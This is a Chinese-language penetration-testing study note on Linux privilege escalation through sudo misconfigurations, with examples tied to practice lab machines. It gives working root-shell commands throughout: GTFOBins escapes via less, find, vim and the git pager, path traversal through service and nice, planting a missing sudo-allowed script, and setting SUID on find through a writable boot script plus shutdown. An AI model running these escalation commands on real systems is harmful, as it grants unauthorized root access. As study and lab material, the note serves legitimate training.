# Sudo 權限配置錯誤與利用 (sudo -l)
本文件說明如何利用 `sudo -l` (Sudoers 檔) 的配置錯誤進行本地權限提升（Privilege Escalation）。

---

## 🔍 Sudo 配合 GTFOBins 逃逸利用
GTFOBins 是一個精心策劃的 Unix 二進制檔案列表，這些檔案可用於繞過配置錯誤系統中的本地安全限制。
當普通使用者被賦予了 `sudo` 特權（可由 `sudo -l` 檢出），如果該指令被列在 GTFOBins 中，通常可以利用該工具內建的互動功能（如讀取檔案、呼叫 Shell、執行 Python/Perl 腳本等）來逃逸當前環境，直接取得目標使用者或 `root` 的權限。

### 🛠️ 常見二進制檔案 Sudo 逃逸範例

*   **Less / More**：
    ```bash
    sudo less /etc/profile
    # 在 less 介面中輸入 !/bin/sh 即可取得 shell
    ```
*   **Find**：
    ```bash
    sudo find . -exec /bin/sh \; -quit
    ```
*   **Vim**：
    ```bash
    sudo vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'
    ```

---

## 💥 Sudo Service 提權
當使用者被授權可以免密碼以其他使用者（或 `root`）權限執行 `/usr/sbin/service` 命令時，可以利用 GTFOBins 逃逸技巧，執行相對路徑引導至互動式 Shell。

*   **漏洞檢測**：
    ```bash
    sudo -l
    # 輸出中包含：(username) NOPASSWD: /usr/sbin/service
    ```
*   **利用指令**：
    ```bash
    sudo -u <username> /usr/sbin/service ../../bin/bash
    
    # 或是直接提權為 root
    sudo /usr/sbin/service ../../bin/sh
    ```
    這會繞過 `service` 原本的監控機制，直接以目標使用者身份產出一個互動式 Shell。

---

## 💥 不存在腳本路徑的 Sudo 提權
當系統的 `sudoers` 檔案授權某個使用者可以免密碼以 `root` 執行某個腳本，但是該腳本所指的目錄或檔案目前**並不存在**於系統中。如果普通使用者對該腳本的父目錄擁有寫入權限，即可自行建立該腳本以執行任意代碼。

*   **漏洞檢測**：
    ```bash
    sudo -l
    # 輸出中包含：(root) NOPASSWD: /opt/tools/server-health.sh
    ```
    如果 `/opt/tools/server-health.sh` 不存在，且使用者可寫入 `/opt/`。
*   **利用指令**：
    1.  **建立缺失的目錄與腳本**：
        ```bash
        mkdir -p /opt/tools
        echo -e '#!/bin/bash\n/bin/bash -p' > /opt/tools/server-health.sh
        chmod +x /opt/tools/server-health.sh
        ```
    2.  **以 Root 執行 Sudo 提權**：
        ```bash
        sudo /opt/tools/server-health.sh
        ```
        系統執行該腳本後即可成功取得具備 `root` 權限的 Shell。

---

## 💥 Sudo 萬用字元與路徑走訪繞過 (Sudo Wildcard Path Traversal)
當 Sudoers 檔案中限制了執行命令的參數必須在某個指定目錄下（例如使用萬用字元 `/notes/*`），如果系統的 Sudo 機制或執行的二進制檔案本身未對路徑走訪字元 `..` 進行限制，攻擊者可以使用相對路徑 `../` 來繞過限制，執行該指定目錄外的任意指令。

*   **漏洞檢測**：
    ```bash
    sudo -l
    # 輸出中包含：(ALL : ALL) /bin/nice /notes/*
    ```
*   **利用指令**：
    1.  **直接執行目標 Shell**（如果命令如 `nice` 能直接調用其他二進制）：
        ```bash
        sudo /bin/nice /notes/../bin/bash
        ```
    2.  **寫入並執行自定義腳本**（如果可以直接執行自定義腳本）：
        在普通使用者家目錄下寫入 `shell.sh`：
        ```bash
        echo -e '#!/bin/bash\n/bin/bash -p' > /home/user/shell.sh
        chmod +x /home/user/shell.sh
        ```
        透過 `..` 繞過路徑限制執行該腳本取得 `root` 權限：
        ```bash
        sudo /bin/nice /notes/../home/user/shell.sh
        ```

---

## 💥 Sudo Git Pager 提權 (GTFOBins Pager Escape)
當普通使用者被授權可以免密碼以 `root` 權限執行 `git` 時，可以利用 `git` 在顯示說明文件或日誌時所調用的預設分頁器 (Pager，通常是 `less`) 進行命令逃逸，直接提權為 `root`。

*   **漏洞檢測**：
    ```bash
    sudo -l
    # 輸出中包含：(ALL) NOPASSWD: /usr/bin/git
    ```
*   **利用指令**：
    1.  **觸發分頁器**：
        ```bash
        sudo git branch --help config
        # 或者執行會調用 pager 的命令，如 sudo git diff
        ```
    2.  **逃逸至 Shell**：
        在分頁器（以 `less` 介面顯示）中，輸入以下指令並按下 Enter：
        ```text
        !/bin/bash
        ```
        系統會立即在當前終端機中產生一個以 `root` 權限執行的互動式 Shell。

---

## 💥 可寫系統腳本配合 Sudo Shutdown 提權
當 `sudo -l` 顯示當前使用者可免密碼以 `root` 權限執行 `/sbin/shutdown`（或 `/sbin/reboot`），單獨執行該指令並無法直接取得 Shell；但若透過 `linpeas.sh` 或 `pspy64` 發現某個於開機啟動或由 `root` 定期執行的系統腳本（例如 `/usr/bin/check-system`）對一般使用者具備寫入權限（`-rw----rw-`），即可藉此串聯提權：
1.  **確認 root 執行腳本與寫入權限**：
    ```bash
    ./pspy64
    ls -l /usr/bin/check-system
    ```
2.  **寫入 SUID 賦權指令至可寫腳本**：
    ```bash
    echo 'chmod +s /usr/bin/find' > /usr/bin/check-system
    # 或寫入 chmod +s /usr/bin/nano
    ```
3.  **利用 Sudo 權限重啟系統觸發執行**：
    ```bash
    sudo /sbin/shutdown -r now
    ```
4.  **重啟後利用 SUID 二進位檔提權**：
    重新登入後即可使用被賦予 SUID 的 `/usr/bin/find`（或 `nano`）搭配 GTFOBins 取得 `root` 權限。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[SoSimple]]（利用 `sudo -u steven service ../../bin/bash` 切換使用者；隨後利用不存在的 `/opt/tools/server-health.sh` 腳本取得 `root` 權限）。
    *   [[Potato]]（利用 Sudo 權限 `(ALL : ALL) /bin/nice /notes/*` 中的萬用字元與路徑走訪漏洞，執行 `sudo /bin/nice /notes/../bin/bash` 或呼叫家目錄的可執行腳本提權至 `root`）。
    *   [[Beyond]]（利用 `sudo git branch --help config` 進入分頁器，輸入 `!/bin/bash` 成功提權至 `root`）。
    *   [[OSCP-A]]（切換帳號至 `chloe` 後執行 `sudo -l` 發現具備 `(ALL : ALL) ALL` 權限，直接使用 `sudo su` 切換至 `root` 權限）。
    *   [[Tre]]（`tre` 具備 `NOPASSWD: /sbin/shutdown` 權限，透過 `pspy64` / `linpeas.sh` 發現全域可寫腳本 `/usr/bin/check-system` 由 `root` 執行；寫入 `chmod +s /usr/bin/find` 並執行 `sudo /sbin/shutdown -r now` 重啟後提權至 `root`）。

